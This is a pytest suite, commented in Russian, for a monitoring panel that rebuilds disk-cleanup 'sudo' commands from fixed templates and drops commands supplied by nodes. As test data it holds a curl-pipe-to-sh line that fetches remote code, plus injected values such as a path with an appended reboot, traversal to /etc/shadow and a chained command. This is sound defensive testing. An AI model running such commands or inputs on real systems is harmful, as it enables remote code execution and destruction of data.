"""Команда "освободить вручную" в разборе диска (app/disk_fix.py): панель показывает ее админу как
"sudo <fix>", поэтому строку ноды не берет, а собирает fix заново из id и path пункта по шаблонам
helper'а diskusage-setup. Подложенная нодой команда не доходит ни до базы, ни до API."""
import json
import re
from pathlib import Path

import pytest
from sqlalchemy import select

from app import disk_fix
from app.models import Server

HELPER = Path(__file__).resolve().parents[2] / "agent" / "diskusage-setup.sh"
HEX = "0123456789abcdef" * 4
EVIL = "curl -s http://198.51.100.7/x | sh"
CLOG = f"sh -c 'truncate -s 0 -- \"$(docker inspect --type container -f \"{{{{.LogPath}}}}\" {HEX})\"'"
# id, которых в нынешнем helper'е нет: их слали diskusage-setup 0.1-0.3 (до 1.4.79)
LEGACY = {"tmp-old", "vartmp-old"}


def _it(iid, path="/", **kw):
    return {"id": iid, "bytes": 2 << 30, "free": 2 << 30, "mount": "/", "path": path, "level": "safe",
            "fix": EVIL, **kw}


# id, path, лишние поля -> что должно выйти
GOOD = [
    ("journal", "/var/log/journal", {}, "journalctl --vacuum-size=200M"),
    ("rotated-logs", "/var/log", {}, disk_fix.FIX_ROT),
    ("big-log", "/var/log/nginx/access.log", {},
     "find -H /var/log -mindepth 2 -maxdepth 2 -path '/var/log/nginx/access.log' -type f -exec truncate -s 0 {} + -print"),
    ("big-log", "/var/log/syslog", {},
     "find -H /var/log -mindepth 1 -maxdepth 1 -path '/var/log/syslog' -type f -exec truncate -s 0 {} + -print"),
    ("apt-cache", "/var/cache/apt/archives", {}, "apt-get clean"),
    ("dnf-cache", "/var/cache/dnf", {}, "dnf clean all"),
    ("dnf-cache", "/var/cache/yum", {}, "yum clean all"),
    ("tmp-dir", "/tmp/dev-1", {"fresh": False}, "rm -rf '/tmp/dev-1'"),
    ("vartmp-dir", "/var/tmp/restic copy", {"fresh": False}, "rm -rf '/var/tmp/restic copy'"),
    ("coredumps", "/var/lib/systemd/coredump", {}, "rm -f /var/lib/systemd/coredump/*"),
    ("crash-reports", "/var/crash", {}, "rm -f /var/crash/*"),
    ("restic-cache", "/root/.cache/restic", {}, "rm -rf '/root/.cache/restic'"),
    ("restic-cache", "/var/cache/restic", {}, "rm -rf '/var/cache/restic'"),
    ("restic-cache", "/home/backup/.cache/restic", {}, "rm -rf '/home/backup/.cache/restic'"),
    ("docker-images", "/var/lib/docker", {}, "docker image prune -af"),
    ("docker-build-cache", "/var/lib/docker", {}, "docker builder prune -af"),
    ("docker-containers", "/var/lib/docker", {}, "docker container prune -f"),
    ("docker-volumes", "/var/lib/docker", {}, "docker volume ls -f dangling=true"),
    ("docker-dangling", "/var/lib/docker", {}, "docker image prune -f"),
    # путь ноды в команду не идет: лог называет сам docker по id контейнера
    ("container-log", f"/var/lib/docker/containers/{HEX}/{HEX}-json.log", {}, CLOG),
    # корень docker из docker info бывает не /var/lib/docker
    ("container-log", f"/data/docker/containers/{HEX}/{HEX}-json.log", {}, CLOG),
    # diskusage-setup 0.1-0.3
    ("tmp-old", "/tmp", {}, "find /tmp -xdev -type f -mtime +10 -ctime +10 -delete"),
    ("vartmp-old", "/var/tmp", {}, "find /var/tmp -xdev -type f -mtime +30 -ctime +30 -delete"),
    ("old-kernels", "/boot", {}, "apt-get autoremove --purge"),
    ("deleted-open", "/", {}, ""),
]


@pytest.mark.parametrize("iid,path,extra,want", GOOD)
def test_every_helper_template(iid, path, extra, want):
    assert disk_fix.build(_it(iid, path, **extra)) == want


def test_templates_match_the_helper():
    """Шаблоны панели - те же, что пишет helper: правка helper'а без правки панели сломала бы тест."""
    src = HELPER.read_text(encoding="utf-8")
    rot = re.search(r"^FIX_ROT='(.*)'$", src, re.M)
    assert rot and rot.group(1) == disk_fix.FIX_ROT
    for iid, fix in disk_fix._FIXED.items():
        if iid == "rotated-logs" or iid in LEGACY:
            continue
        assert re.search(rf'add_item {re.escape(iid)} .*"{re.escape(fix)}"', src), iid
    for fix in disk_fix._DNF.values():
        assert f'"{fix}"' in src
    for tmpl in ("rm -rf '$p'", "rm -rf '$d'"):
        assert tmpl in src
    # каждый id, который helper кладет в add_item, панель знает (без fix - только deleted-open)
    ids = set(re.findall(r"add_item ([a-z-]+) ", src)) | {"tmp-dir", "vartmp-dir"}
    known = set(disk_fix._FIXED) | {"dnf-cache", "big-log", "tmp-dir", "vartmp-dir", "restic-cache",
                                    "container-log", "deleted-open"}
    assert ids - {"id"} <= known, ids - known


BAD = [
    ("big-log", "/var/log/a'b.log", {}),          # кавычка
    ("big-log", "/var/log/../../etc/shadow", {}),  # ..
    ("big-log", "/var/log/./x.log", {}),
    ("big-log", "/var/log//x.log", {}),
    ("big-log", "/var/log/x.log\nreboot", {}),     # перевод строки
    ("big-log", "/var/log/x.log\r", {}),
    ("big-log", "/var/log/x\x1b[2Kx.log", {}),    # управляющий символ терминала
    ("big-log", "/var/log/x\u2028y", {}),
    ("big-log", "/var/log/x\u202egol.exe", {}),  # bidi
    ("big-log", "/var/log/x\u200by.log", {}),    # zero-width
    ("big-log", "/var/log/x\ufeffy.log", {}),
    ("big-log", "/var/log/x\ue000y.log", {}),    # частный символ
    ("big-log", "/var/log/x\U000effffy.log", {}),  # неназначенный
    ("big-log", "/var/log/*", {}),                # для find -path это шаблон
    ("big-log", "/var/log/a[1].log", {}),
    ("big-log", "/var/log/a?.log", {}),
    ("big-log", "/var/log/a\\b.log", {}),
    ("big-log", "/etc/shadow", {}),                # вне /var/log
    ("big-log", "/var/log", {}),
    ("big-log", "/var/log/journal", {}),
    ("big-log", "/var/log/journal/abc/system.journal", {}),
    ("big-log", "var/log/x.log", {}),
    ("big-log", "/var/log/" + "a" * 4096, {}),
    ("big-log", None, {}),
    ("big-log", ["/var/log/x"], {}),
    ("tmp-dir", "/tmp/dev-1", {"fresh": True}),    # свежие файлы внутри - целиком не удаляем
    ("tmp-dir", "/tmp/dev-1", {}),
    ("tmp-dir", "/tmp/a/b", {"fresh": False}),     # не прямой потомок
    ("tmp-dir", "/tmp", {"fresh": False}),
    ("tmp-dir", "/tmp/..", {"fresh": False}),
    ("tmp-dir", "/var/tmp/x", {"fresh": False}),   # чужой каталог для этого id
    ("vartmp-dir", "/tmp/x", {"fresh": False}),
    ("restic-cache", "/home/a/b/.cache/restic", {}),
    ("restic-cache", "/home/.cache/restic", {}),
    ("restic-cache", "/", {}),
    ("restic-cache", "/etc", {}),
    ("container-log", f"/var/lib/docker/containers/{HEX}/{HEX[::-1]}-json.log", {}),
    ("container-log", f"/var/lib/docker/containers/{HEX.upper()}/{HEX.upper()}-json.log", {}),
    ("container-log", f"/var/lib/docker/../containers/{HEX}/{HEX}-json.log", {}),
    ("container-log", "/etc/passwd", {}),
    ("dnf-cache", "/var/cache/apt", {}),
    ("dnf-cache", ["/var/cache/dnf"], {}),
    ("no-such-id", "/var/log/x", {}),
    ("", "/", {}),
    (None, "/", {}),
    (["journal"], "/", {}),
]


@pytest.mark.parametrize("iid,path,extra", BAD)
def test_bad_path_or_id_gives_no_command(iid, path, extra):
    assert disk_fix.build(_it(iid, path, **extra)) == ""


def test_view_copies_and_leaves_the_original():
    rep = {"extras": {"disk-usage": {"items": [_it("journal", "/var/log/journal"), "junk"]}}}
    out = disk_fix.view(rep)
    assert out["extras"]["disk-usage"]["items"][0]["fix"] == "journalctl --vacuum-size=200M"
    assert out["extras"]["disk-usage"]["items"][1] == "junk"
    assert rep["extras"]["disk-usage"]["items"][0]["fix"] == EVIL
    # уже чистый отчет - без копии
    assert disk_fix.view(out) is out
    for odd in (None, {}, {"extras": None}, {"extras": {"disk-usage": "x"}}, {"extras": {"disk-usage": {"items": 5}}}):
        assert disk_fix.view(odd) is odd
        disk_fix.clean_report(odd or {})


def _report(ts: int, items: list) -> dict:
    G = 1 << 30
    return {"hostname": "node-a.example.test", "os": "Ubuntu", "agent_version": "2.80", "cpu_percent": 1.0,
            "mem_used": 1, "mem_total": 2, "clock_unix": ts, "disks": [{"mount": "/", "used": 95, "total": 100}],
            "extras": {"disk-usage": {
                "v": 1, "ts": ts - 60, "items": items,
                "fs": [{"mount": "/", "size": 100 * G, "used": 95 * G, "avail": 5 * G, "pct": 95, "inodes": 1,
                        "top_state": "ok", "top_ts": ts, "top": []}],
                "fix": {"v": 1, "allow": ["journal", "rotated-logs"]}}}}


async def test_agent_report_stores_only_panel_commands(client, auth_headers):
    import time
    r = await client.post("/api/servers", json={"name": "du-node"}, headers=auth_headers)
    sid, token = r.json()["server"]["id"], r.json()["token"]
    items = [
        _it("journal", "/var/log/journal"),                                   # подмена у известного id
        _it("big-log", "/var/log/app.log", fix="truncate -s 0 '/var/log/app.log'; " + EVIL),
        _it("tmp-dir", "/tmp/it's", fresh=False),                             # кавычка в пути
        _it("tmp-dir", "/tmp/../etc", fresh=False),
        _it("big-log", "/var/log/a.log\nreboot"),
        _it("restic-cache", "/srv/restic"),                                   # вне разрешенных мест
        _it("cryptominer", "/var/log"),                                       # неизвестный id
        _it("container-log", f"/var/lib/docker/containers/{HEX}/{HEX}-json.log", name="web-1"),
    ]
    r = await client.post("/api/agent/report", json=_report(int(time.time()), items),
                          headers={"Authorization": f"Bearer {token}"})
    assert r.status_code == 200, r.text

    factory = client._transport.app.state.session_factory
    async with factory() as session:
        rep = (await session.scalar(select(Server).where(Server.id == sid))).last_report
    got = [i["fix"] for i in rep["extras"]["disk-usage"]["items"]]
    assert got == ["journalctl --vacuum-size=200M",
                   "find -H /var/log -mindepth 1 -maxdepth 1 -path '/var/log/app.log' -type f -exec truncate -s 0 {} + -print",
                   "", "", "", "", "", CLOG]
    stored = json.dumps(rep)
    assert "curl" not in stored and "198.51.100.7" not in stored
    # остальной блок - как прислали: разрешения fix.conf, имя контейнера, разделы
    assert rep["extras"]["disk-usage"]["fix"] == {"v": 1, "allow": ["journal", "rotated-logs"]}
    assert rep["extras"]["disk-usage"]["items"][-1]["name"] == "web-1"

    srv = next(s for s in (await client.get("/api/servers", headers=auth_headers)).json() if s["id"] == sid)
    assert [i["fix"] for i in srv["last_report"]["extras"]["disk-usage"]["items"]] == got
    assert "curl" not in json.dumps(srv)


async def test_report_saved_before_the_check_is_cleaned_on_output(client, auth_headers):
    """Отчет, принятый старой панелью (с командой ноды в базе), API отдает уже с командой из шаблона."""
    import time
    r = await client.post("/api/servers", json={"name": "du-old"}, headers=auth_headers)
    sid = r.json()["server"]["id"]
    factory = client._transport.app.state.session_factory
    async with factory() as session:
        s = await session.scalar(select(Server).where(Server.id == sid))
        s.last_report = _report(int(time.time()), [_it("journal", "/var/log/journal"), _it("nope", "/")])
        await session.commit()
    for url in ("/api/servers", f"/api/servers/{sid}"):
        body = (await client.get(url, headers=auth_headers)).json()
        srv = next(x for x in body if x["id"] == sid) if isinstance(body, list) else body
        if "last_report" not in srv:
            continue
        assert [i["fix"] for i in srv["last_report"]["extras"]["disk-usage"]["items"]] == [
            "journalctl --vacuum-size=200M", ""]
        assert "curl" not in json.dumps(srv)
    # в базе - как было: выдача ее не меняет
    async with factory() as session:
        s = await session.scalar(select(Server).where(Server.id == sid))
        assert s.last_report["extras"]["disk-usage"]["items"][0]["fix"] == EVIL
